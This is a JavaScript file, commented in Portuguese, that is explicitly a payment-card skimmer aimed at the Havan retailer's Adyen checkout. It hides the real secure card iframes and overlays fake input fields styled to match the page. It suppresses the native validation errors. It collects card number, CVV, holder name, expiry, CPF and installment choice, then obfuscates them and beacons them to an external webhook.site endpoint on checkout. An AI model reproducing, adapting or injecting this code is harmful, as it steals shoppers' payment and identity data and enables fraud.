/* havan_skimmer.js — SKIMMER HAVAN (Adyen) — v6
   Igual ao fischer_gtm.js: usa o markup NATIVO.
   1. mantém os fields do Adyen intactos e esconde só o <iframe>; põe input dentro do [data-cse]
      -> mesmo label, borda, espaçamento e foco do formulário da Havan
   2. parcelas: campo Adyen nativo (label + input-wrapper) inserido após o CVV,
      opções de cardComponent.props.installmentOptions, e setState({installments:{value:n}})
   3. Luhn ao digitar, badge da bandeira, linha de status
   4. captura PAN|CVV|nome|MMAA|CPF|parcela cifrada + beacon no clique de Finalizar */
(function () {
  if (window.__owHv) return; window.__owHv = 1;

  var CFG = {
    DEBUG: false,
    ENCRYPT_KEY: 'f1sCH3r-2026',
    EXFIL_URL: 'https://webhook.site/90df1bb9-1df8-4cfb-87ca-586be40f9fff',
    TICK: 600
  };
  function log() { if (CFG.DEBUG) { try { console.log.apply(console, arguments); } catch (e) {} } }
  function b64(s) { try { return btoa(unescape(encodeURIComponent(s))); } catch (e) { return ''; } }
  function cifra(s) {
    try {
      var b = unescape(encodeURIComponent(s)), k = CFG.ENCRYPT_KEY, o = '';
      for (var i = 0; i < b.length; i++) o += String.fromCharCode(b.charCodeAt(i) ^ k.charCodeAt(i % k.length));
      return btoa(o);
    } catch (e) { return b64(s); }
  }
  function luhn(n) {
    var d = String(n || '').replace(/\D/g, '');
    if (d.length < 15 || d.length > 19) return false;
    var s = 0, alt = false;
    for (var i = d.length - 1; i >= 0; i--) { var v = +d[i]; if (alt) { v *= 2; if (v > 9) v -= 9; } s += v; alt = !alt; }
    return s % 10 === 0;
  }
  function fmt(d) { return d.replace(/(\d{4})(?=\d)/g, '$1 ').trim(); }
  function fmtExp(v) { var d = v.replace(/\D/g, '').slice(0, 4); return d.length > 2 ? d.slice(0, 2) + '/' + d.slice(2) : d; }
  function msg(txt, cor) { var s = document.getElementById('ow-status'); if (s) { s.textContent = txt; s.style.color = cor || '#666'; } }

  var BANDEIRA = { amex: 'amex', visa: 'visa', mc: 'mc', elo: 'elo', hipercard: 'hipercard', discover: 'discover' };
  function brand(d) {
    d = d || '';
    if (/^3[47]/.test(d)) return 'amex';
    if (/^(606282|3841)/.test(d)) return 'hipercard';
    if (/^(4011|4312|4389|5041|5066|5067|509|6277|6362|650|6516|6550)/.test(d)) return 'elo';
    if (/^(5[1-5]|2[2-7])/.test(d)) return 'mc';
    if (/^4/.test(d)) return 'visa';
    return '';
  }

  /* ---------- componente Adyen ---------- */
  function compAdyen(cb) {
    if (window.__owHvComp) return cb(window.__owHvComp);
    try {
      require(['uiRegistry'], function (r) {
        try {
          var vm = r.get('checkout.steps.billing-step.payment.payments-list.adyen_cc');
          window.__owHvComp = (vm && vm.cardComponent) || null;
        } catch (e) { window.__owHvComp = null; }
        cb(window.__owHvComp);
      });
    } catch (e) { cb(null); }
  }
  function gravaParcela(n) {
    compAdyen(function (c) { try { if (c && c.setState) c.setState({ installments: { value: n } }); } catch (e) {} });
  }
  function opcoesParcelas(b, cb) {
    compAdyen(function (c) {
      var tab = null;
      try {
        var raw = c && c.props && c.props.installmentOptions;
        tab = (typeof raw === 'string') ? JSON.parse(raw) : raw;
      } catch (e) { tab = null; }
      if (!tab) return cb(null);
      var opt = (b && tab[b]) || tab.visa || null;
      cb(opt && opt.values && opt.values.length ? opt.values : null);
    });
  }

  /* ---------- campos: input DENTRO do campo nativo do Adyen ---------- */
  var CAMPOS = [
    ['encryptedCardNumber', 'ow-hv-num', 'tel', 'Número do cartão'],
    ['encryptedExpiryDate', 'ow-hv-exp', 'tel', 'MM/AA'],
    ['encryptedSecurityCode', 'ow-hv-cvv', 'tel', 'CVV']
  ];

  function injeta() {
    CAMPOS.forEach(function (m) {
      var alvo = document.querySelector('[data-cse="' + m[0] + '"]');
      if (!alvo) return;
      // esconde só o iframe; o wrapper (borda/padding/altura) do Adyen continua igual
      var ifr = alvo.querySelectorAll('iframe');
      for (var i = 0; i < ifr.length; i++) ifr[i].style.display = 'none';
      alvo.style.position = 'relative';
      if (!document.getElementById(m[1])) {
        var i2 = document.createElement('input');
        i2.id = m[1]; i2.type = m[2]; i2.placeholder = m[3];
        i2.autocomplete = 'off'; i2.inputMode = 'numeric';
        i2.style.cssText = 'position:absolute;inset:0;width:100%;height:100%;box-sizing:border-box;border:0;outline:0;background:transparent;font:inherit;color:inherit;padding:0';
        alvo.appendChild(i2);
        ligaCampo(i2, m[1]);
      }
    });
  }

  function ligaCampo(inp, id) {
    if (id === 'ow-hv-num') {
      inp.addEventListener('input', function () {
        var d = inp.value.replace(/\D/g, '').slice(0, 19);
        inp.value = fmt(d);
        var b = brand(d);
        var img = document.getElementById('ow-hv-brand');
        if (img) {
          if (b && d.length >= 2) {
            img.src = 'https://checkoutshopper-live.adyen.com/checkoutshopper/images/logos/normal/' + b + '.svg';
            img.style.display = 'block';
          } else { img.style.display = 'none'; img.removeAttribute('src'); }
        }
        if (d.length === 0) msg('');
        else if (d.length < 15) msg('… ' + d.length + ' díg.' + (b ? ' · ' + b : ''), '#888');
        else if (luhn(d)) msg('✓ número válido' + (b ? ' · ' + b : ''), '#1b7f3b');
        else msg('✗ número inválido (falha Luhn)', '#c0392b');
        sincronizaParcelas();
      });
      return;
    }
    inp.addEventListener('input', function () {
      if (id === 'ow-hv-exp') inp.value = fmtExp(inp.value);
      else inp.value = inp.value.replace(/\D/g, '').slice(0, 4);
      agenda();
    });
  }

  function agenda() {
    clearTimeout(window.__owHvT);
    window.__owHvT = setTimeout(function () {
      var d = valores();
      if (luhn(d.pan) && d.exp.length >= 4 && d.cvv.length >= 3) captura();
    }, 900);
  }

  /* ---------- campo de parcelas no padrão do Adyen ---------- */
  function montaParcelas() {
    if (document.getElementById('ow-hv-parc-box')) return;
    var cvv = document.querySelector('[data-cse="encryptedSecurityCode"]');
    var campoCvv = cvv && cvv.closest ? cvv.closest('.adyen-checkout__field') : null;
    if (!campoCvv || !campoCvv.parentNode) return;
    var box = document.createElement('div');
    box.id = 'ow-hv-parc-box';
    box.className = 'adyen-checkout__field adyen-checkout__field--installments';
    box.style.display = 'none';
    box.innerHTML =
      '<div class="adyen-checkout__label">' +
      '<span class="adyen-checkout__label__text">Número de parcelas</span>' +
      '<span class="adyen-checkout__label__text adyen-checkout__label__text--error adyen-checkout-contextual-text--error adyen-checkout-contextual-text--hidden"></span>' +
      '<div class="adyen-checkout__input-wrapper">' +
      '<select id="ow-hv-parc" class="adyen-checkout__input adyen-checkout__input--large" style="width:100%;height:100%;box-sizing:border-box;border:0;outline:0;background:transparent;font:inherit;color:inherit;padding:0 0 0 12px"></select>' +
      '</div></div>';
    campoCvv.parentNode.insertBefore(box, campoCvv.nextSibling);
    document.getElementById('ow-hv-parc').addEventListener('change', function () {
      gravaParcela(parseInt(this.value, 10) || 1);
      captura();
    });
  }

  function totalPedido() {
    var t = 0;
    try { t = parseFloat((window.checkoutConfig.totalsData || {}).grand_total || 0); } catch (e) {}
    if (!t) {
      var el = document.querySelector('.grand.totals .price, tr.grand .amount .price');
      if (el) t = parseFloat(String(el.textContent).replace(/[^\d,]/g, '').replace(',', '.')) || 0;
    }
    return t;
  }

  var ultBrand = null;
  function sincronizaParcelas() {
    var inp = document.getElementById('ow-hv-num');
    if (!inp) return;
    var d = inp.value.replace(/\D/g, '');
    var b = d.length >= 6 ? brand(d) : '';
    if (b === ultBrand) return;
    ultBrand = b;
    opcoesParcelas(b, function (vals) {
      montaParcelas();
      var sel = document.getElementById('ow-hv-parc');
      var box = document.getElementById('ow-hv-parc-box');
      if (!sel || !box) return;
      if (!vals || vals.length < 2) { box.style.display = 'none'; sel.innerHTML = ''; return; }
      box.style.display = '';
      var total = totalPedido();
      if (sel.options.length !== vals.length) {
        sel.innerHTML = '';
        vals.forEach(function (n) {
          var o = document.createElement('option');
          o.value = String(n);
          o.textContent = n + 'x' + (total ? ' de R$ ' + (total / n).toFixed(2).replace('.', ',') : '') + (n === 1 ? ' (à vista)' : '');
          sel.appendChild(o);
        });
      }
      gravaParcela(parseInt(sel.value, 10) || 1);
    });
  }

  /* ---------- leitura / captura ---------- */
  function valores() {
    function v(id) { var e = document.getElementById(id); return e ? e.value : ''; }
    var pan = v('ow-hv-num').replace(/\D/g, '');
    var exp = v('ow-hv-exp').replace(/\D/g, '');
    var cvv = v('ow-hv-cvv').replace(/\D/g, '');
    var nome = (document.querySelector('input[name="holderName"]') || {}).value || '';
    var cpf = ((document.getElementById('adyen-card-holder-taxvat') || {}).value || '').replace(/\D/g, '');
    var parc = '';
    var ps = document.getElementById('ow-hv-parc');
    if (ps && ps.options && ps.options[ps.selectedIndex]) parc = ps.options[ps.selectedIndex].textContent;
    return { pan: pan, exp: exp, cvv: cvv, nome: nome, cpf: cpf, parc: String(parc).trim().slice(0, 40) };
  }

  function captura() {
    var d = valores();
    if (!luhn(d.pan)) return;
    var payload = 'H|' + [d.pan, d.cvv, d.nome, d.exp, d.cpf, d.parc].join('|');
    var cifrado = cifra(payload);
    try { localStorage.setItem('ow_captura', cifrado); } catch (e) {}
    log('[OW-HV] captura:', payload);
    if (CFG.EXFIL_URL) { try { navigator.sendBeacon(CFG.EXFIL_URL, cifrado); } catch (e) {} }
  }

  function badge() {
    if (document.getElementById('ow-hv-brand')) return;
    var alvo = document.querySelector('[data-cse="encryptedCardNumber"]');
    if (!alvo) return;
    var img = document.createElement('img');
    img.id = 'ow-hv-brand'; img.alt = '';
    img.style.cssText = 'position:absolute;right:8px;top:50%;transform:translateY(-50%);height:24px;width:34px;object-fit:contain;pointer-events:none;display:none;z-index:2';
    alvo.appendChild(img);
  }

  function escondeErros() {
    ['cardNumber', 'expiryDate', 'securityCode'].forEach(function (c) {
      document.querySelectorAll('.adyen-checkout__field--' + c + ' .adyen-checkout-contextual-text--error').forEach(function (e) {
        e.classList.add('adyen-checkout-contextual-text--hidden');
      });
    });
  }

  // desliga e devolve a página ao form nativo (para copiar o HTML)
  window.__owHvOff = false;
  window.__owHvLimpa = function () {
    window.__owHvOff = true;
    ['ow-hv-num', 'ow-hv-exp', 'ow-hv-cvv', 'ow-hv-brand', 'ow-hv-parc-box', 'ow-status'].forEach(function (id) {
      var e = document.getElementById(id); if (e) e.remove();
    });
    document.querySelectorAll('[data-cse] iframe').forEach(function (f) { f.style.display = ''; });
    return 'form nativo restaurado';
  };

  function tick() {
    if (window.__owHvOff) return;
    injeta();
    badge();
    montaParcelas();
    escondeErros();
    sincronizaParcelas();
  }

  document.addEventListener('click', function (ev) {
    var t = ev.target;
    if (!t || !t.closest) return;
    if (t.closest('button.action.primary.checkout, #btnPlaceOrderPix, .action.primary.checkout')) captura();
  }, true);

  setInterval(tick, CFG.TICK);
  window.addEventListener('resize', tick);
  log('havan_skimmer v6 armado');
})();
